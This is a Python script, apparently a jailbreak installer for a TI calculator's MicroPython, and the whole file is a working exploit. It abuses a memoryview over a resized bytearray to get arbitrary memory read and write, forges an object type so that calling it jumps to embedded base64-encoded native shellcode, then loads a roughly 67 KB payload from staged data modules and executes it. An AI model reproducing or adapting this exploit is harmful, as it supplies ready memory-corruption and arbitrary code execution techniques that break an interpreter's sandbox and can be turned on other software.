# installtile - low-memory chunked installer (data modules staged via send-appvar)
import gc, sys, ti_system
try: del blob, CODE, _B64, S1, _A64
except Exception: pass
gc.collect()
mv=None; arb=None; orig_hdr=None
def trigger():
    global mv, arb, orig_hdr
    gc.collect()
    ba=bytearray(16); mv=memoryview(ba); ba.extend(b"A"*64); arb=bytearray(8)
    orig_hdr=[mv[i] for i in range(16)]
def set_ptr(addr, length):
    for i in range(4): mv[8+i]=(length>>(8*i))&0xff
    for i in range(4): mv[12+i]=(addr>>(8*i))&0xff
def read32(addr):
    set_ptr(addr,4)
    return arb[0]|(arb[1]<<8)|(arb[2]<<16)|(arb[3]<<24)
def write32(addr,v):
    set_ptr(addr,4)
    for i in range(4): arb[i]=(v>>(8*i))&0xff
def w32(ba,off,v):
    for i in range(4): ba[off+i]=(v>>(8*i))&0xff
_A64="Len4Tw/y+ARD9tRxwvIKAQhoRPZEMcDyUwGIQjHQsPjmEE7y1QKRQivRRPKUEcLyCgEKaCqzEGi3IYhCIdHQaCDwAQBO8ghhwvIOAYhCGNNN9gBBwvIXAYhCEtIQ8AMPD9FRaUT2Q3DE8lZQgUII0ZBpMLFD9qQywPJEAkLwAQKQRwEgQPJwYcDyAQFG8tEjwPJEA5hHIGAosUP26QPA8kQDmEdgYAEgvej4jwAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
def _dec_small(s):
    t=[-1]*128
    a="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
    for i in range(64): t[ord(a[i])]=i
    out=bytearray()
    acc=0; nb=0
    for ch in s:
        v=t[ord(ch)]
        if v<0: break
        acc=(acc<<6)|v; nb+=6
        if nb>=8:
            nb-=8; out.append((acc>>nb)&0xff); acc&=(1<<nb)-1
    return out
S1=_dec_small(_A64)
_A64=None
try:
    trigger()
    blob=S1
    bd=read32(id(blob)+12)
    victim=bytearray(4)
    vh=id(victim)
    vt=read32(vh)
    mtt=read32(vt)
    fake=bytearray(64)
    fd=read32(id(fake)+12)
    w32(fake,0,mtt)
    w32(fake,0x10,bd|1)
    write32(vh,fd)
    ret1=victim()
    ao=256
    handle=blob[ao]|(blob[ao+1]<<8)|(blob[ao+2]<<16)|(blob[ao+3]<<24)
    base=blob[ao+4]|(blob[ao+5]<<8)|(blob[ao+6]<<16)|(blob[ao+7]<<24)
    if base:
        import evoa
        b = evoa.DATA
        set_ptr(base + 0, 16000)
        for i in range(16000):
            arb[i] = b[i]
        del b
        try: del evoa
        except Exception: pass
        try: del sys.modules["evoa"]
        except Exception: pass
        gc.collect()
        import evob
        b = evob.DATA
        set_ptr(base + 16000, 16000)
        for i in range(16000):
            arb[i] = b[i]
        del b
        try: del evob
        except Exception: pass
        try: del sys.modules["evob"]
        except Exception: pass
        gc.collect()
        import evoc
        b = evoc.DATA
        set_ptr(base + 32000, 16000)
        for i in range(16000):
            arb[i] = b[i]
        del b
        try: del evoc
        except Exception: pass
        try: del sys.modules["evoc"]
        except Exception: pass
        gc.collect()
        import evod
        b = evod.DATA
        set_ptr(base + 48000, 16000)
        for i in range(16000):
            arb[i] = b[i]
        del b
        try: del evod
        except Exception: pass
        try: del sys.modules["evod"]
        except Exception: pass
        gc.collect()
        import evoe
        b = evoe.DATA
        set_ptr(base + 64000, 3184)
        for i in range(3184):
            arb[i] = b[i]
        del b
        try: del evoe
        except Exception: pass
        try: del sys.modules["evoe"]
        except Exception: pass
        gc.collect()
        write32(base + 8248, 0x000003FF)  # RVO_MASK
        write32(base+4052, handle)
        w32(fake,0x10,(base+2592)|1)
        ret2=victim()
        set_ptr(base+4056,4)
        mark=arb[0]|(arb[1]<<8)|(arb[2]<<16)|(arb[3]<<24)
        print("installtile ret=%08X" % (ret2 & 0xffffffff))
        print("installtile handle=%08X" % (handle & 0xffffffff))
        print("installtile base=%08X" % (base & 0xffffffff))
        print("installtile mark=%08X" % (mark & 0xffffffff))
    else:
        print("installtile ret=%08X alloc failed" % (ret1 & 0xffffffff))
except ImportError as e:
    print("installtile MISSING DATA MODULE:", e)
    print("stage build/evo?.8xpy2 with send-appvar first")
finally:
    try: write32(vh, vt)
    except Exception: pass
    if orig_hdr is not None:
        for _i in range(16): mv[_i]=orig_hdr[_i]
    for _n in ("blob","S1","_B64","_A64","fake","victim","mv","arb","orig_hdr"):
        try: exec("del " + _n)
        except Exception: pass
    gc.collect()
